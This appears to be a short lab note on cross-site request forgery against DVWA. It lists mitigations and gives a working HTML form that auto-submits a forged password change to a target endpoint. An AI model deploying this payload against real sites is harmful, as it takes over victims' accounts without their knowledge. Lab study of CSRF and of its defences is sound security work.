# CSRF (Cross-Site Request Forgery)

## PoC: change password via forged form
- Host an HTML page that auto-submits a POST to DVWA change-password endpoint.
- Mitigation: Use synchronizer tokens, double-submit cookies, SameSite cookies.

Example of a simple forged form (for lab only):
```html
<form action="http://TARGET/change_password.php" method="POST" id="f">
  <input name="password_new" value="attackerpassword">
  <input name="password_conf" value="attackerpassword">
</form>
<script>document.getElementById('f').submit();</script>
```
